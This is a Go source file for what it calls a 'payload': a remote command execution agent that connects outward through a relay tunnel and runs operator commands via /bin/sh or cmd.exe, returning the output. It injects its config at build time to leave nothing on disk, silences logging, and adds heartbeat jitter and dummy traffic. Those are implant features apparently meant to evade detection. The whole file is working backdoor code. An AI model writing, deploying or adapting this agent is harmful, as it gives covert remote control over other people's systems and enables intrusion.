// Payload: remote command execution agent through Skink relay.
//
// The operator sends one-line commands through the tunnel via
// `skink exec --server <relay> --pass <pass> -- <command>` and receives
// stdout+stderr followed by an ---END--- marker.
//
// Build with:
//
//	skink payload exec --relay relay.example.com:9090 --pass <relay-pass>
//
// Config is injected via ldflags, leaving no config files or env vars on disk.
package main

import (
	"bufio"
	"fmt"
	"net"
	"os"
	"os/exec"
	"runtime"
	"strconv"
	"strings"
	"time"

	"github.com/octagono/skink/src/tunnel"
	log "github.com/schollz/logger"
)

// Overridden by -ldflags -X at build time via skink payload command.
var (
	relayAddr    = "127.0.0.1:9090"
	relayPass    = ""
	subdomain    = ""
	password     = ""
	transport    = "tcp"
	heartbeatSec = "30"
	jitterStr    = "0.4"
	dummyTraffic = ""
)

func main() {
	log.SetLevel("error")

	hbInterval, _ := strconv.Atoi(heartbeatSec)
	if hbInterval <= 0 {
		hbInterval = 30
	}
	jitter, _ := strconv.ParseFloat(jitterStr, 64)
	if jitter < 0 || jitter > 1 {
		jitter = 0.4
	}

	// Start local listener on random port
	listener, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		os.Exit(1)
	}
	port := listener.Addr().(*net.TCPAddr).Port
	defer listener.Close()

	cfg := tunnel.Config{
		ServerAddr: relayAddr,
		ServerPass: relayPass,
		Subdomain:  subdomain,
		Password:   password,
		TunnelType: tunnel.TunnelTypeTCP,
		LocalAddr:  fmt.Sprintf("127.0.0.1:%d", port),
		Transport:  transport,
		Heartbeat: tunnel.HeartbeatConfig{
			Interval: time.Duration(hbInterval) * time.Second,
			Jitter:   jitter,
		},
	}
	if dummyTraffic != "" {
		if dur, err := time.ParseDuration(dummyTraffic); err == nil {
			cfg.DummyTrafficInterval = dur
		}
	}

	client := tunnel.NewClient(cfg)
	go func() {
		_ = client.Start()
	}()

	// Accept tunnel-forwarded connections and execute commands
	for {
		conn, err := listener.Accept()
		if err != nil {
			continue
		}
		go handleExec(conn)
	}
}

func handleExec(conn net.Conn) {
	defer conn.Close()
	scanner := bufio.NewScanner(conn)
	for scanner.Scan() {
		line := strings.TrimSpace(scanner.Text())
		if line == "" {
			continue
		}

		var cmd *exec.Cmd
		switch runtime.GOOS {
		case "windows":
			cmd = exec.Command("cmd.exe", "/c", line)
		default:
			cmd = exec.Command("/bin/sh", "-c", line)
		}
		output, err := cmd.CombinedOutput()
		if err != nil {
			fmt.Fprintf(conn, "error: %v\n%s", err, output)
		} else {
			_, _ = conn.Write(output)
		}
		fmt.Fprintln(conn, "---END---")
	}
}
